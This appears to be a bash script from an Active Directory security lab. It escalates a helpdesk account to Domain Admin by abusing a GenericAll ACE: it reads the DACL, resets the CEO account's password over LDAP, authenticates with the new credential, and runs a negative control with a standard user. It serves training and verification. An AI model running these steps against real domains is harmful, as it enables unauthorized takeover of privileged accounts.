#!/usr/bin/env bash
# Lab 05 - ACL abuse: a helpdesk group holds GenericAll over a Tier-0 account.
#
# Playbook: section 6 (privilege escalation) and section 7 (lateral movement).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
# shellcheck source=../_lib.sh
source "$(dirname "$HERE")/_lib.sh"

LAB_ID="05"
LAB_SLUG="acl-abuse-password-reset"
LAB_TITLE="ACL abuse: reset a Tier-0 password through GenericAll"
LAB_SECTIONS="6,7"
evidence_init "$HERE/evidence"
require_lab

HD_USER="hd.support"
HD_PASS="Support2026!"
CEO_NEW="Pwn3d!Ceo2026"
WORK="$HERE/work"
mkdir -p "$WORK"

HD_SID="$("$PYTHON" "$ROOT/tools/sid_from_ldap.py" \
  --host "$DC_IP" --domain "$DOMAIN" --user "$HD_USER" --password "$HD_PASS" \
  --base "$BASE_DN" --sam Helpdesk 2>/dev/null | tail -n1)"
echo "[*] Helpdesk SID: ${HD_SID:-unknown}"

{
  banner "5.1 Read the DACL of the Tier-0 account as a helpdesk user"
  echo "[*] identity: ${DOMAIN}\\${HD_USER} (member of Helpdesk, no admin rights)"
  echo "[*] target  : ceo (member of Domain Admins)"
  echo
  # No -principal filter here: the trustee in the ACE is the Helpdesk *group*,
  # not hd.support's own SID, so filtering on the user would hide the edge.
  imp dacledit -action read -target ceo \
    -dc-ip "$DC_IP" "$DOMAIN/$HD_USER:$HD_PASS" 2>&1 || true
} 2>&1 | tee "$EVIDENCE/01-dacl-read.txt"

if grep -qiE 'fullcontrol|0x000f01ff|0x10000000|genericall' "$EVIDENCE/01-dacl-read.txt"; then
  check_pass "Helpdesk holds an allow-ACE on the CEO object" \
    "DACL read shows a full-control grant"
else
  check_fail "Helpdesk holds an allow-ACE on the CEO object" \
    "no full-control ACE rendered in the DACL dump"
fi
if [ -n "$HD_SID" ] && grep -qF "$HD_SID" "$EVIDENCE/01-dacl-read.txt"; then
  check_pass "Trustee is the Helpdesk group" "ACE references ${HD_SID}"
elif grep -qi 'helpdesk' "$EVIDENCE/01-dacl-read.txt"; then
  check_pass "Trustee is the Helpdesk group" "ACE references LAB\\Helpdesk"
else
  check_fail "Trustee is the Helpdesk group" "Helpdesk not visible in the ACE"
fi

{
  banner "5.2 Reset the Tier-0 password using the misconfigured ACL"
  echo "[*] no Domain Admin credential is used in this step"
  "$PYTHON" "$ROOT/tools/ad_password_reset.py" \
    --host "$DC_IP" --domain "$DOMAIN" \
    --user "$HD_USER" --password "$HD_PASS" \
    --target ceo --new-password "$CEO_NEW" --base "$BASE_DN" || true
} 2>&1 | tee "$EVIDENCE/02-password-reset.txt"

if grep -q "LDAP result: 0" "$EVIDENCE/02-password-reset.txt"; then
  check_pass "LDAP write accepted" "unicodePwd replace returned resultCode 0"
else
  check_fail "LDAP write accepted" "password reset was refused"
fi

{
  banner "5.3 Authenticate as the compromised Tier-0 identity"
  "$PYTHON" "$ROOT/tools/ad_whoami.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user ceo --password "$CEO_NEW" \
    --base "$BASE_DN" --json-out "$EVIDENCE/03-ceo-whoami.json" || true
} 2>&1 | tee "$EVIDENCE/03-tier0-identity.txt"

if grep -qi 'CN=Domain Admins' "$EVIDENCE/03-tier0-identity.txt"; then
  check_pass "CEO account is Domain Admin" "memberOf contains CN=Domain Admins"
else
  check_fail "CEO account is Domain Admin" "Domain Admins membership not shown"
fi
if [ "$(json_get "$EVIDENCE/03-ceo-whoami.json" adminCount 2>/dev/null)" = "1" ]; then
  check_pass "adminCount confirms protected Tier-0 object" "adminCount=1"
fi

{
  banner "5.4 Negative control: a standard user cannot perform the same write"
  "$PYTHON" "$ROOT/tools/ad_password_reset.py" \
    --host "$DC_IP" --domain "$DOMAIN" \
    --user bob.user --password 'Bob!Pass2026' \
    --target ceo --new-password 'Denied!2026' --base "$BASE_DN" 2>&1 || true
  echo
  echo "[*] the negative control is expected to fail with insufficient access rights"
} 2>&1 | tee "$EVIDENCE/04-negative-control.txt"

if grep -qiE "insufficient|refused|LDAP result: (5|50)|resultCode 50" "$EVIDENCE/04-negative-control.txt"; then
  check_pass "Standard user cannot reset the CEO password" \
    "bob.user write denied (insufficient access rights)"
else
  check_fail "Standard user cannot reset the CEO password" \
    "bob.user write was not clearly denied"
fi

{
  banner "5.5 The previous CEO password no longer works"
  "$PYTHON" "$ROOT/tools/smb_credcheck.py" \
    --host "$DC_IP" --domain "$DOMAIN" --user ceo --password 'Ceo!Pass2026' || true
} 2>&1 | tee "$EVIDENCE/05-old-password.txt"

if grep -q "-> invalid" "$EVIDENCE/05-old-password.txt"; then
  check_pass "Password reset invalidated the old credential" "Ceo!Pass2026 rejected after the reset"
fi

finish_lab "Escalated from a helpdesk account to Domain Admin by abusing a GenericAll ACE, then proved the new Tier-0 credential."
